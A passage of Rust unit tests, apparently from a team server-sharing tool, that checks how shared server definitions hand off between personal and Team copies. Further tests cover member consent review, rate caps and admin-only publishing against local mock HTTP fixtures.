        fn one_selection_that_needs_setup_does_not_block_the_others() {
            crate::secrets::tests::with_isolated_vault(|| {
                let mut two = publisher_registry();
                let profile = two.active_profile_id();
                two.servers.push(stdio("other", "Other", "y"));
                two.profiles
                    .iter_mut()
                    .find(|p| p.id == profile)
                    .unwrap()
                    .enabled_server_ids
                    .push("other".into());
                let remote = team_server_export(&two);
                let before = synced(&two, &remote, 1);
                let other = team_copy(&before, "other");
                crate::registry::save(&before).unwrap();
                crate::secrets::set_secret(
                    &other,
                    crate::secrets::HTTP_AUTH_KEY,
                    "independent-synthetic",
                )
                .unwrap();

                let (r, _, handoffs) = share(&before, &remote, &["mine", "other"]);

                let outcomes: Vec<_> = handoffs
                    .iter()
                    .map(|h| (h.id.as_str(), h.outcome))
                    .collect();
                assert_eq!(
                    outcomes,
                    [
                        ("mine", HandoffOutcome::Switched),
                        ("other", HandoffOutcome::Attention)
                    ]
                );
                let mine = team_copy(&r, "mine");
                assert!(r.is_enabled(&profile, &mine) && !r.is_enabled(&profile, "mine"));
                assert!(r.is_enabled(&profile, "other") && !r.is_enabled(&profile, &other));
                assert_eq!(crate::local_auth::owner_in(&r, &mine).unwrap(), "mine");
                assert_eq!(crate::local_auth::owner_in(&r, &other).unwrap(), other);
                crate::secrets::delete_secret(&other, crate::secrets::HTTP_AUTH_KEY).unwrap();
            });
        }

        #[test]
        fn resharing_a_changed_server_keeps_its_team_copy_in_use() {
            crate::secrets::tests::with_isolated_vault(|| {
                for kind in [LocalValue::None, LocalValue::Env, LocalValue::Launch] {
                    let (mut edited, merged) = handed_off_with(kind);
                    let expected = local_value(&edited.servers[0]);
                    let profile = edited.active_profile_id();
                    assert!(
                        crate::local_auth::bound_copy_enabled(&edited, "mine"),
                        "the first share handed off"
                    );
                    edited
                        .servers
                        .iter_mut()
                        .find(|s| s.id == "mine")
                        .unwrap()
                        .args
                        .push("--new".into());

                    let predicted = preview(&edited, &merged, &["mine"]);
                    assert_eq!(predicted[0].team_change, "Update");
                    assert_eq!(
                        predicted[0].local.outcome,
                        HandoffOutcome::Kept,
                        "{kind:?}: {}",
                        predicted[0].local.message
                    );

                    let (r, _, handoffs) = share(&edited, &merged, &["mine"]);
                    assert_eq!(
                        handoffs[0].outcome,
                        HandoffOutcome::Kept,
                        "{:?}",
                        handoffs[0]
                    );
                    let copy = team_copy(&r, "mine");
                    assert!(r.is_enabled(&profile, &copy), "the Team copy stays in use");
                    assert!(!r.is_enabled(&profile, "mine"));
                    assert_eq!(crate::local_auth::owner_in(&r, &copy).unwrap(), "mine");
                    assert_eq!(
                        local_value(r.servers.iter().find(|s| s.id == copy).unwrap()),
                        expected,
                        "{kind:?}: the local value follows the original"
                    );
                }
            });
        }

        #[test]
        fn a_shared_launch_input_server_reaches_owner_and_members() {
            crate::secrets::tests::with_isolated_vault(|| {
                let mut personal = publisher_registry();
                with_local_value(&mut personal.servers[0], LocalValue::Launch);
                let profile = personal.active_profile_id();

                let predicted = preview(&personal, &json!([]), &["mine"]);
                assert_eq!(predicted[0].local.outcome, HandoffOutcome::Switched);
                let (r, published, handoffs) = share(&personal, &json!([]), &["mine"]);
                assert_eq!(
                    handoffs[0].outcome,
                    HandoffOutcome::Switched,
                    "{:?}",
                    handoffs[0]
                );
                let copy = team_copy(&r, "mine");
                assert!(r.is_enabled(&profile, &copy) && !r.is_enabled(&profile, "mine"));
                assert_eq!(crate::local_auth::owner_in(&r, &copy).unwrap(), "mine");

                // The next sync keeps the owner's local value and binding.
                let mut again = r.clone();
                apply_team_config(
                    &mut again,
                    "publisher-test",
                    &stored_definition(&json!({"servers": published})),
                );
                let owner_copy = again.servers.iter().find(|s| s.id == copy).unwrap();
                assert_eq!(local_value(owner_copy).as_deref(), Some("/work"));
                assert!(again.is_enabled(&profile, &copy));
                assert_eq!(crate::local_auth::owner_in(&again, &copy).unwrap(), "mine");

                // A member receives a Team copy to set up, with the input vaulted.
                let mut member = base_registry();
                member.servers.clear();
                let outcome = apply_team_config(
                    &mut member,
                    "publisher-test",
                    &stored_definition(&json!({"servers": published})),
                );
                assert_eq!((outcome.blocked, outcome.review), (0, 1));
                let input = &member.servers[0].launch.as_ref().unwrap().inputs[0];
                assert!(input.secret && input.value.is_none());
            });
        }

        #[test]
        fn launch_input_flags_are_not_part_of_consent() {
            let mut vaulted = base_registry().servers[0].clone();
            with_local_value(&mut vaulted, LocalValue::Launch);
            let mut plain = vaulted.clone();
            vaulted.launch.as_mut().unwrap().inputs[0].secret = true;
            vaulted.launch.as_mut().unwrap().inputs[0].value = None;
            assert_eq!(consent_fingerprint(&vaulted), consent_fingerprint(&plain));
            plain.launch.as_mut().unwrap().inputs[0].key = "OTHER".into();
            assert_ne!(consent_fingerprint(&vaulted), consent_fingerprint(&plain));
        }

        #[test]
        fn a_failed_reshare_never_leaves_both_routes_off() {
            crate::secrets::tests::with_isolated_vault(|| {
                let (mut edited, merged) = handed_off();
                let profile = edited.active_profile_id();
                edited
                    .servers
                    .iter_mut()
                    .find(|s| s.id == "mine")
                    .unwrap()
                    .args = vec!["--new".into()];
                let ids = vec!["mine".to_string()];
                let published =
                    additive_server_set(&merged, &selected_export(&edited, &ids).unwrap()).unwrap();
                let mut r = synced(&edited, &published, 2);
                let copy = team_copy(&r, "mine");
                // Something the owner typed into the Team copy on its own.
                r.servers.iter_mut().find(|s| s.id == copy).unwrap().env =
                    vec![serde_json::from_value(
                        json!({"key":"REGION","value":"independent","secret":false}),
                    )
                    .unwrap()];

                let handoffs = finish_publisher_share(&mut r, &edited, &ids, 2).unwrap();

                assert_eq!(handoffs[0].outcome, HandoffOutcome::Attention);
                assert!(handoffs[0]
                    .message
                    .ends_with("Your personal server is back on in this profile."));
                assert!(r.is_enabled(&profile, "mine"));
                assert_eq!(
                    r.servers.iter().find(|s| s.id == copy).unwrap().env[0]
                        .value
                        .as_deref(),
                    Some("independent")
                );
            });
        }

        #[test]
        fn a_deleted_and_reshared_definition_hands_off_every_time() {
            crate::secrets::tests::with_isolated_vault(|| {
                let personal = publisher_registry();
                for round in 0..24 {
                    let remote = team_server_export(&personal);
                    let deleted = synced(&synced(&personal, &remote, 1), &json!([]), 1);
                    assert!(
                        deleted.team.as_ref().unwrap().managed_server_ids.is_empty(),
                        "a deleted definition leaves no mapping behind"
                    );
                    let mut changed = deleted.clone();
                    changed
                        .servers
                        .iter_mut()
                        .find(|s| s.id == "mine")
                        .unwrap()
                        .args = vec![format!("--round-{round}")];
                    let (r, _, handoffs) = share(&changed, &json!([]), &["mine"]);
                    assert_eq!(
                        handoffs[0].outcome,
                        HandoffOutcome::Switched,
                        "round {round}: {:?}",
                        handoffs[0]
                    );
                    assert_eq!(r.team.as_ref().unwrap().managed_server_ids.len(), 1);
                }
                // A leftover mapping from an older client never decides the handoff.
                let remote = team_server_export(&personal);
                let mut r = synced(&personal, &remote, 2);
                r.team
                    .as_mut()
                    .unwrap()
                    .managed_server_ids
                    .insert("team_mine-stale".into(), "mine".into());
                assert_eq!(team_copy(&r, "mine"), member_id(&r, "mine"));
                assert_eq!(
                    finish_publisher_share(&mut r, &personal, &["mine".into()], 2).unwrap()[0]
                        .outcome,
                    HandoffOutcome::Switched
                );
            });
        }

        #[test]
        fn definitions_compare_in_the_form_the_service_stores() {
            crate::secrets::tests::with_isolated_vault(|| {
                let mut personal = publisher_registry();
                personal.servers[0].env =
                    vec![serde_json::from_value(json!({"key":"API_TOKEN","secret":true})).unwrap()];
                // The service drops every `secret` flag and `value` before saving.
                let stored = stored_definition(&team_server_export(&personal));
                assert!(!stored.to_string().contains("\"secret\""));
                let local = team_server_export(&personal);
                let compared = build_push_preview(1, &stored, &local).unwrap();
                assert!(compared.changed.is_empty() && compared.definitions.is_empty());
                let selections = preview(&synced(&personal, &stored, 1), &stored, &["mine"]);
                assert_eq!(selections[0].team_change, "Already shared");
                assert_eq!(selections[0].local.outcome, HandoffOutcome::Switched);

                personal.servers[0]
                    .env
                    .push(serde_json::from_value(json!({"key":"REGION","secret":false})).unwrap());
                let compared =
                    build_push_preview(1, &stored, &team_server_export(&personal)).unwrap();
                assert_eq!(compared.changed, ["Mine"], "a new key is a real change");
            });
        }

        #[test]
        fn the_share_picker_hint_uses_the_last_sync() {
            crate::secrets::tests::with_isolated_vault(|| {
                let personal = publisher_registry();
                let mine =
                    |r: &Registry| r.servers.iter().find(|s| s.id == "mine").unwrap().clone();
                assert_eq!(personal_share_hint(&personal, &mine(&personal)), None);

                let remote = team_server_export(&personal);
                let synced_only = synced(&personal, &remote, 1);
                assert_eq!(
                    personal_share_hint(&synced_only, &mine(&synced_only)),
                    Some("Shared. The Team copy is not in use in this profile.")
                );
                let (handed, _) = handed_off();
                assert_eq!(
                    personal_share_hint(&handed, &mine(&handed)),
                    Some("Shared. The Team copy is in use in this profile.")
                );
                let remote =
                    json!([{"id":"mine-portal","name":"MINE","transport":"stdio","command":"x"}]);
                let other = synced(&personal, &remote, 1);
                assert_eq!(
                    personal_share_hint(&other, &mine(&other)),
                    Some("The team has a different server with this name. Sharing adds a separate definition.")
                );
            });
        }

        #[test]
        fn the_notice_says_what_was_uploaded_and_which_route_is_on() {
            let handoff = |name: &str, outcome, message: &str| LocalHandoff {
                id: name.to_lowercase(),
                name: name.into(),
                outcome,
                message: message.into(),
            };
            assert_eq!(
                publish_summary(4, false, None, &[handoff("Linear", HandoffOutcome::Switched, "Now uses the Team copy in this profile.")]),
                "Already shared with your team (version 4). Nothing new was uploaded.\nLinear: Now uses the Team copy in this profile."
            );
            let result = PublishResult {
                proposal: None,
                version: 5,
                published: true,
                local_setup_error: None,
                handoffs: vec![handoff(
                    "Vercel",
                    HandoffOutcome::Attention,
                    "Needs setup. Your personal server stays on in this profile.",
                )],
                summary: String::new(),
            };
            assert!(result.needs_attention());
            assert!(!PublishResult::whole_set(5).needs_attention());
            assert_eq!(
                PublishResult::whole_set(5).summary,
                "Shared with your team (version 5)."
            );
        }
    }
}

#[cfg(test)]
mod report_idle_memo_tests {
    use super::*;

    #[test]
    fn idle_report_memo_follows_the_logs_and_inputs() {
        let data = crate::registry::DataDirTestEnv::new("report-idle-memo");
        let audit = data.dir.join("audit.jsonl");
        std::fs::write(&audit, "{\"ts\":1}\n").unwrap();
        let stamp = report_log_stamp(&["audit"]);
        assert!(!report_is_idle("calls", stamp.as_ref(), 7));
        remember_report_idle("calls", stamp, 7);
        assert!(report_is_idle(
            "calls",
            report_log_stamp(&["audit"]).as_ref(),
            7
        ));
        // Another report, other inputs or unrelated files do not share the memo.
        assert!(!report_is_idle(
            "usage",
            report_log_stamp(&["audit"]).as_ref(),
            7
        ));
        assert!(!report_is_idle(
            "calls",
            report_log_stamp(&["audit"]).as_ref(),
            8
        ));
        std::fs::write(data.dir.join("audit.jsonl.lock"), "").unwrap();
        std::fs::write(data.dir.join("registry.json"), "{}").unwrap();
        assert!(report_is_idle(
            "calls",
            report_log_stamp(&["audit"]).as_ref(),
            7
        ));
        // A new audit line reads again.
        std::fs::write(&audit, "{\"ts\":1}\n{\"ts\":2}\n").unwrap();
        assert!(!report_is_idle(
            "calls",
            report_log_stamp(&["audit"]).as_ref(),
            7
        ));
    }
}

#[cfg(test)]
mod member_review_tests {
    use super::*;

    #[test]
    fn sync_regression_publish_preserves_disabled_servers_and_metadata() {
        let complete = json!({"servers":[
            {"id":"paused", "name":"Paused", "transport":"http", "url":"https://1.2.3.4/mcp",
             "disabled":true, "note":"Keep until renewal", "future":{"owner":"ops"}},
            {"id":"existing", "name":"Existing", "transport":"http", "url":"https://1.2.3.4/old",
             "note":"Dashboard notes", "future":{"owner":"finance"}}
        ], "futurePolicy":{"keep":true}});
        let fixture = tiny_http::Server::http("127.0.0.1:0").unwrap();
        let url = format!("http://{}", fixture.server_addr());
        let stored = complete.clone();
        let server = std::thread::spawn(move || {
            let request = fixture
                .recv_timeout(std::time::Duration::from_secs(5))
                .unwrap()
                .unwrap();
            let mut view = stored;
            if !request.url().ends_with("?manage=1") {
                view["servers"]
                    .as_array_mut()
                    .unwrap()
                    .retain(|s| s["disabled"] != true);
                for entry in view["servers"].as_array_mut().unwrap() {
                    entry.as_object_mut().unwrap().remove("note");
                }
            }
            request
                .respond(tiny_http::Response::from_string(
                    json!({"version":4,"config":view}).to_string(),
                ))
                .unwrap();
            let mut request = fixture
                .recv_timeout(std::time::Duration::from_secs(5))
                .unwrap()
                .unwrap();
            let mut body = String::new();
            request.as_reader().read_to_string(&mut body).unwrap();
            request
                .respond(tiny_http::Response::from_string(
                    json!({"version":5}).to_string(),
                ))
                .unwrap();
            serde_json::from_str::<Value>(&body).unwrap()
        });
        let (version, config) =
            fetch_config_for_update(&url, "review-team", "fixture-token").unwrap();
        let selected = json!([
            {"id":"new", "name":"New", "transport":"http", "url":"https://1.2.3.4/new"},
            {"id":"existing", "name":"Edited", "transport":"http", "url":"https://1.2.3.4/edited"}
        ]);
        let servers = additive_server_set(&config["servers"], &selected).unwrap();
        let config = replace_server_set(config, servers).unwrap();
        push_config(&url, "review-team", "fixture-token", &config, version).unwrap();
        let published = server.join().unwrap();
        let index = server_index(&published["config"]["servers"]).unwrap();
        assert_eq!(index.get("paused"), Some(&&complete["servers"][0]));
        assert_eq!(index["existing"]["note"], complete["servers"][1]["note"]);
        assert_eq!(
            index["existing"]["future"],
            complete["servers"][1]["future"]
        );
        assert_eq!(index["existing"]["url"], selected[1]["url"]);
        assert!(index.contains_key("new"));
        assert_eq!(
            published["config"]["futurePolicy"],
            complete["futurePolicy"]
        );
        assert_eq!(published["base_version"], 4);
    }

    #[test]
    fn sync_regression_editing_disabled_definition_keeps_it_disabled() {
        let mut reg = bound_personal_registry();
        let before = reg.clone();
        let selected = selected_export(&reg, &["remote".into()]).unwrap();
        let mut remote = selected.clone();
        remote[0]["disabled"] = json!(true);
        remote[0]["note"] = json!("Paused in dashboard");
        let merged = additive_server_set(&remote, &selected).unwrap();
        assert_eq!(merged, remote);
        let preview =
            share_selections(&reg, &remote, &selected, &json!({"servers":merged})).unwrap();
        assert_eq!(preview[0].team_change, "Already shared");
        assert_eq!(preview[0].local.outcome, HandoffOutcome::NotEnabled);
        assert_eq!(
            preview[0].local.message,
            "Removed or disabled by the team. Your personal server stays off."
        );
        let mut edited = selected;
        edited[0]["url"] = json!("https://1.2.3.4/edited");
        let merged = additive_server_set(&remote, &edited).unwrap();
        assert_eq!(merged[0]["disabled"], true);
        assert_eq!(merged[0]["note"], remote[0]["note"]);
        assert_eq!(merged[0]["url"], edited[0]["url"]);
        stage_team_config(&mut reg, "review-team", &json!({"servers":merged}), 3, &[]).unwrap();
        assert!(reg
            .servers
            .iter()
            .all(|s| s.source.as_deref() != Some("team:review-team")));
        let handoffs = stage_publisher_handoffs(&mut reg, &before, &["remote".into()], false);
        assert_eq!(handoffs[0].outcome, HandoffOutcome::NotEnabled);
        assert!(!reg.server_enabled("remote"));
    }

    fn bound_personal_registry() -> Registry {
        let mut reg = registry();
        reg.version = 3;
        stage_team_config(&mut reg, "review-team", &config("first"), 1, &[]).unwrap();
        decide(&mut reg, "server:remote", true);
        let managed = reg
            .servers
            .iter()
            .find(|s| s.id == remote_id(&reg))
            .unwrap()
            .clone();
        let mut personal = managed.clone();
        personal.id = "remote".into();
        personal.source = None;
        personal.unknown_fields.remove(TEAM_ORIGINAL_ID_FIELD);
        personal.enabled = false;
        reg.servers.push(personal.clone());
        crate::local_auth::bind(&mut reg, &managed, &personal).unwrap();
        reg
    }

    #[test]
    fn sync_regression_remote_delete_or_disable_keeps_personal_off() {
        for role in ["admin", "member"] {
            // A dashboard disable is absent from the runtime view, just like deletion.
            // Also accept a full management payload without importing a disabled row.
            let mut disabled = config("first");
            disabled["servers"][1]["disabled"] = json!(true);
            for removed in [json!({"servers":[]}), disabled] {
                let mut reg = bound_personal_registry();
                reg.team.as_mut().unwrap().role = role.into();
                let mut other = reg.profiles[0].clone();
                other.id = "other".into();
                other.enabled_server_ids.push("remote".into());
                reg.profiles.push(other);
                stage_team_config(&mut reg, "review-team", &removed, 2, &[]).unwrap();
                assert!(!reg.server_enabled("remote"), "role={role}");
                assert!(reg
                    .profiles
                    .iter()
                    .all(|p| !p.enabled_server_ids.contains(&"remote".into())));
                assert!(reg
                    .servers
                    .iter()
                    .all(|s| saved_team_original_id(s) != Some("remote")));
                assert_eq!(
                    reg.servers
                        .iter()
                        .find(|s| s.id == "remote")
                        .unwrap()
                        .url
                        .as_deref(),
                    Some("https://1.2.3.4/mcp")
                );
                let personal = reg.servers.iter().find(|s| s.id == "remote").unwrap();
                assert_eq!(
                    personal_share_hint(&reg, personal),
                    Some("Removed or disabled by the team. Your personal server stays off.")
                );
                // The off state and its explanation survive a registry round trip.
                reg = serde_json::from_value(json!(reg)).unwrap();
                stage_team_config(&mut reg, "review-team", &removed, 3, &[]).unwrap();
                // Re-enable from the dashboard needs fresh review, with neither route running.
                stage_team_config(&mut reg, "review-team", &config("first"), 4, &[]).unwrap();
                let id = remote_id(&reg);
                assert!(server_change_held(&reg, &id));
                assert!(!reg.server_enabled(&id));
                assert!(!reg.server_enabled("remote"));
                decide(&mut reg, "server:remote", true);
                assert!(reg.server_enabled(&id));
                assert!(!reg.server_enabled("remote"));
                // An old binding must not resurrect the revoked original when leaving later.
                remove_team(&mut reg, "review-team");
                assert!(!reg.server_enabled("remote"));
            }
        }
    }

    #[test]
    fn sync_regression_disconnect_restores_bound_personal_route() {
        let mut reg = bound_personal_registry();
        remove_team(&mut reg, "review-team");
        assert!(reg.server_enabled("remote"));
        assert!(reg.is_enabled("default", "remote"));
    }

    #[test]
    fn sync_regression_member_cannot_publish_management_config() {
        // This helper holds the data-dir test lock and installs DataDirOverride.
        crate::secrets::tests::with_isolated_vault(|| {
            crate::registry::save(&registry()).unwrap();
            assert_eq!(
                preview_push_selected(&["remote".into()]).unwrap_err(),
                "only a team admin can share servers"
            );
            assert_eq!(
                push_selected(&["remote".into()], 1, "unused").unwrap_err(),
                "only a team admin can share servers"
            );
            assert_eq!(
                preview_push_current().unwrap_err(),
                "only a team admin can push the shared config"
            );
            assert_eq!(
                push_current(1, "unused").unwrap_err(),
                "only a team admin can push the shared config"
            );
        });
    }
    fn registry() -> Registry {
        Registry { team: Some(serde_json::from_value(json!({"teamId":"review-team", "serverUrl":"https://teams.toolport.app", "role":"member"})).unwrap()), ..Default::default() }
    }

    fn config(command: &str) -> Value {
        json!({"servers":[
            {"id":"stdio", "name":"Local tool", "transport":"stdio", "command":command, "args":[], "env":[]},
            {"id":"remote", "name":"Public tool", "transport":"http", "url":"https://1.2.3.4/mcp", "env":[]}
        ], "instructions":{"content":"Reviewed instructions"}, "screeningPolicy":{"minSafetyLevel":"ask"},
            "rateLimits":[{"id":"daily-calls", "window":"day", "maxCalls":5, "tool":"stdio/echo"}], "callAuditExport":true})
    }

    fn decide(reg: &mut Registry, key: &str, accept: bool) {
        let hash = member_review(reg).unwrap().pending[key].hash.clone();
        decide_member_change(reg, key, &hash, accept).unwrap();
    }

    fn remote_id(reg: &Registry) -> String {
        reg.servers
            .iter()
            .find(|s| saved_team_original_id(s) == Some("remote"))
            .unwrap()
            .id
            .clone()
    }

    #[test]
    fn member_review_removal_or_invalid_definition_revokes_consent() {
        let mut reg = registry();
        reg.version = 3;
        let cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:remote", true);
        let managed = reg
            .servers
            .iter()
            .find(|s| s.id == remote_id(&reg))
            .unwrap()
            .clone();
        let mut personal = managed.clone();
        personal.id = "remote".into();
        personal.source = None;
        personal.unknown_fields.remove(TEAM_ORIGINAL_ID_FIELD);
        personal.enabled = false;
        reg.servers.push(personal.clone());
        crate::local_auth::bind(&mut reg, &managed, &personal).unwrap();
        let duplicate = json!({"servers":[cfg["servers"][1].clone(), cfg["servers"][1].clone()]});
        let invalid = json!({"servers":[{"id":"remote", "transport":"http", "url":"invalid"}]});
        let unusable = json!({"servers":[{"id":"remote", "transport":"stdio"}]});
        for (index, removed) in [json!({"servers":[]}), duplicate, invalid, unusable]
            .into_iter()
            .enumerate()
        {
            let version = 2 + index as i64 * 3;
            stage_team_config(&mut reg, "review-team", &removed, version, &[]).unwrap();
            let review = member_review(&reg).unwrap();
            assert!(!review.pending.contains_key("server:remote"));
            assert!(!review.accepted.contains_key("server:remote"));
            assert!(!review.held_access.contains_key("remote"));
            assert!(reg
                .servers
                .iter()
                .all(|s| s.source.as_deref() != Some("team:review-team")));
            assert!(!reg.server_enabled("remote") && !reg.is_enabled("default", "remote"));
            assert_eq!(
                reg.servers.iter().find(|s| s.id == "remote").unwrap().url,
                personal.url
            );
            stage_team_config(&mut reg, "review-team", &removed, version + 1, &[]).unwrap();
            assert_eq!(reg.servers.len(), 1);
            stage_team_config(&mut reg, "review-team", &cfg, version + 2, &[]).unwrap();
            assert!(member_review(&reg)
                .unwrap()
                .pending
                .contains_key("server:remote"));
            let id = remote_id(&reg);
            assert!(server_change_held(&reg, &id));
            assert!(!reg.server_enabled(&id));
            decide(&mut reg, "server:remote", true);
        }
    }

    #[test]
    fn member_review_round2_reverted_floors_return_to_accepted_policy() {
        use crate::registry::SafetyLevel::{Off, Strict};
        let mut reg = registry();
        let accepted = json!({"servers":[], "denyDestructive":false, "screeningPolicy":{"minSafetyLevel":"off"}});
        stage_team_config(&mut reg, "review-team", &accepted, 1, &[]).unwrap();
        // Off already matches the member's accepted policy when review is seeded.
        let strict = json!({"servers":[], "denyDestructive":true, "screeningPolicy":{
            "minSafetyLevel":"strict", "forceHumanApproval":true, "forceContentDefense":true,
            "forceQuarantineOnDrift":true, "forceBlockOnInjection":true, "forcePiiRedaction":true}});
        stage_team_config(&mut reg, "review-team", &strict, 2, &[]).unwrap();
        assert_eq!(reg.team_min_safety_level, Strict);
        assert!(reg.team_forced_deny_destructive);
        stage_team_config(&mut reg, "review-team", &accepted, 3, &[]).unwrap();
        assert!(member_review(&reg).unwrap().pending.is_empty());
        assert_eq!(reg.team_min_safety_level, Off);
        assert!(
            !reg.team_forced_deny_destructive
                && !reg.team_forced_human_approval
                && !reg.team_forced_content_defense
                && !reg.team_forced_quarantine_on_drift
                && !reg.team_forced_block_on_injection
                && !reg.team_forced_pii_redaction
        );
    }

    #[test]
    fn member_review_round2_description_does_not_hold_working_server() {
        ignored_field_does_not_hold("description");
    }

    #[test]
    fn member_review_round2_env_value_does_not_hold_working_server() {
        ignored_field_does_not_hold("env-value");
    }

    fn ignored_field_does_not_hold(field: &str) {
        let mut reg = registry();
        let mut cfg = config("first");
        cfg["servers"][1]["env"] = json!([{"key":"TOKEN", "secret":true}]);
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:remote", true);
        let id = remote_id(&reg);
        if field == "description" {
            cfg["servers"][1]["description"] = json!("Documentation only");
        } else {
            cfg["servers"][1]["env"][0]["value"] = json!("ignored-value");
        }
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert!(!member_review(&reg)
            .unwrap()
            .pending
            .contains_key("server:remote"));
        assert!(!server_change_held(&reg, &id));
        assert!(reg.server_enabled(&id));
        cfg["servers"][1]["env"][0]["secret"] = json!(false);
        stage_team_config(&mut reg, "review-team", &cfg, 4, &[]).unwrap();
        assert!(server_change_held(&reg, &id));
        assert!(!reg.server_enabled(&id));
    }

    #[test]
    fn member_review_round2_launch_literal_changes_still_require_review() {
        let mut reg = registry();
        let mut cfg = config("first");
        cfg["servers"][0]["args"] = json!(["<launch-input>"]);
        cfg["servers"][0]["launch"] =
            json!({"bindings":[{"index":0,"parts":[{"kind":"literal","value":"/"}]}],"inputs":[]});
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:stdio", true);
        cfg["servers"][0]["launch"]["bindings"][0]["parts"][0]["value"] = json!(":");
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert!(
            member_review(&reg).unwrap().pending["server:stdio"]
                .fields
                .iter()
                .any(|f| f.before.contains("\"value\": \"/\"")
                    && f.after.contains("\"value\": \":\""))
        );
    }

    #[test]
    fn member_review_round2_push_403_preserves_authorization_errors() {
        for body in [
            json!({"error":"forbidden"}),
            json!({"error":"admin role was revoked"}),
            json!({"error":"Confirm two-factor authentication to continue", "code":"step_up_required"}),
        ] {
            let (url, server) = serve(403, body.clone());
            let error = push_config(
                &url,
                "review-team",
                "fixture-token",
                &json!({"servers":[]}),
                4,
            )
            .unwrap_err();
            server.join().unwrap();
            assert_eq!(error, format!("server returned 403: {body}"));
        }
    }

    #[test]
    fn member_review_round2_new_and_stricter_rate_caps_apply_immediately() {
        let mut reg = registry();
        let mut cfg =
            json!({"servers":[], "rateLimits":[{"id":"calls", "window":"day", "maxCalls":10}]});
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 10);
        decide(&mut reg, "policy", true);
        cfg["rateLimits"][0]["maxCalls"] = json!(5);
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 5);
        cfg["rateLimits"][0]["maxCalls"] = json!(10);
        stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 10);
        assert!(member_review(&reg).unwrap().pending.is_empty());
    }

    #[test]
    fn member_review_round2_stricter_rate_cap_applies_before_review() {
        let mut reg = registry();
        let mut cfg =
            json!({"servers":[], "rateLimits":[{"id":"calls", "window":"day", "maxCalls":10}]});
        apply_team_config(&mut reg, "review-team", &cfg);
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        cfg["rateLimits"][0]["maxCalls"] = json!(5);
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 5);
        assert!(member_review(&reg).unwrap().pending.contains_key("policy"));
    }

    #[test]
    fn member_review_round2_removed_rejected_new_server_returns_as_fresh_review() {
        let mut reg = registry();
        let cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:remote", false);
        stage_team_config(&mut reg, "review-team", &json!({"servers":[]}), 2, &[]).unwrap();
        assert!(reg.servers.is_empty());
        stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
        assert!(member_review(&reg)
            .unwrap()
            .pending
            .contains_key("server:remote"));
        assert!(server_change_held(&reg, &remote_id(&reg)));
    }

    #[test]
    fn member_review_round2_rate_cap_loosening_and_removal_wait_for_consent() {
        let mut reg = registry();
        let mut cfg =
            json!({"servers":[], "rateLimits":[{"id":"calls", "window":"day", "maxCalls":5}]});
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "policy", true);
        cfg["rateLimits"][0]["maxCalls"] = json!(10);
        // A simultaneous new cap applies, but cannot release the accepted cap.
        cfg["rateLimits"]
            .as_array_mut()
            .unwrap()
            .push(json!({"id":"monthly", "window":"month", "maxCalls":100}));
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 5);
        assert_eq!(reg.team.as_ref().unwrap().rate_limits.len(), 2);
        decide(&mut reg, "policy", false);
        stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 5);
        cfg["rateLimits"] = json!([]);
        stage_team_config(&mut reg, "review-team", &cfg, 4, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 5);
        assert!(member_review(&reg).unwrap().pending.contains_key("policy"));
        decide(&mut reg, "policy", true);
        assert!(reg.team.as_ref().unwrap().rate_limits.is_empty());
    }

    #[test]
    fn member_review_preserves_every_access_set_and_disabled_switch() {
        for version in [2, 3] {
            for enabled in [false, true] {
                let mut reg = registry();
                reg.version = version;
                let mut cfg = config("first");
                stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
                decide(&mut reg, "server:remote", true);
                let id = remote_id(&reg);
                let second = reg.add_profile("Second");
                reg.profiles
                    .iter_mut()
                    .find(|p| p.id == second)
                    .unwrap()
                    .enabled_server_ids
                    .push(id.clone());
                reg.set_server_enabled("default", &id, enabled).unwrap();
                let profiles: Vec<_> = reg
                    .profiles
                    .iter()
                    .filter(|p| p.enabled_server_ids.contains(&id))
                    .map(|p| p.id.clone())
                    .collect();
                cfg["servers"][1]["url"] = json!("https://1.2.3.5/mcp");
                stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
                assert!(!reg.is_enabled("default", &id));
                stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
                decide(&mut reg, "server:remote", true);
                let restored: Vec<_> = reg
                    .profiles
                    .iter()
                    .filter(|p| p.enabled_server_ids.contains(&id))
                    .map(|p| p.id.clone())
                    .collect();
                assert_eq!(restored, profiles, "version={version}, enabled={enabled}");
                assert_eq!(
                    reg.server_enabled(&id),
                    enabled || version < 3 && !profiles.is_empty()
                );
            }
        }
    }

    #[test]
    fn member_review_accept_keeps_an_explicit_off_during_the_hold() {
        for bulk in [false, true] {
            let mut reg = registry();
            reg.version = 3;
            let mut cfg = config("first");
            stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
            decide(&mut reg, "server:remote", true);
            let id = remote_id(&reg);
            cfg["servers"][1]["url"] = json!("https://1.2.3.5/mcp");
            stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
            if bulk {
